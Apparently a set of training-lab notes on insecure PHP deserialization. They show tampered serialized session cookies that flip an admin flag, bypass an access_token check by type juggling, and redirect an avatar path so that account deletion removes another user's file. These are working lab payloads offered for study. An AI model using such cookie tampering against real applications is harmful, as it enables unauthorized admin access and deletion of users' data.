# Insecure Deserialization
- Most have to do with Session Cookies, so login first.
- Look for commented lines in main `/` file, like php file references

## Lab 1: Modifying serialized objects
Inspect `Cookie` which is base64 encoded. For example:
1. `Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjoxO30%3d`
2. `sessions` has value:
`O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}%3d`
3. Change attribute `b:1`
4. Encode back. All this using Repeater, without switching to Decoder.
5. Send `GET /admin` 

## Lab 2: Modifying serialized data types
Inspect `Cookie` and send to repeater.
1. `Cookie: session=BASE_64_STRING`
2. Where `session` is:

`O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"vq4su8jine548b50plfc2mz403uplg9e";}`

3. Change values and data types `s:6:"wiener"` and `access_token` to integer equals to `0`: 

`O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}`

4. Send `GET /admin` 


## Lab 3: Using application functionality to exploit insecure deserialization
Goal is to remove file `morale.txt`. In Repeater:

1. `Cookie: session=BASE_64_STRING`
2. Where `session` is:

`O:4:"User":3:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"mn9xey34grvf16m39182l6796s1bmvot";s:11:"avatar_link";s:19:"users/wiener/avatar";}`

3. Change values of `avatar_link` to look like: 

`s:11:"avatar_link";s:23:"/home/carlos/morale.txt"`

4. Send `POST /my-account/delete` which will trigger account deletion of user `wiener` along with file `/home/carlos/morale.txt` 
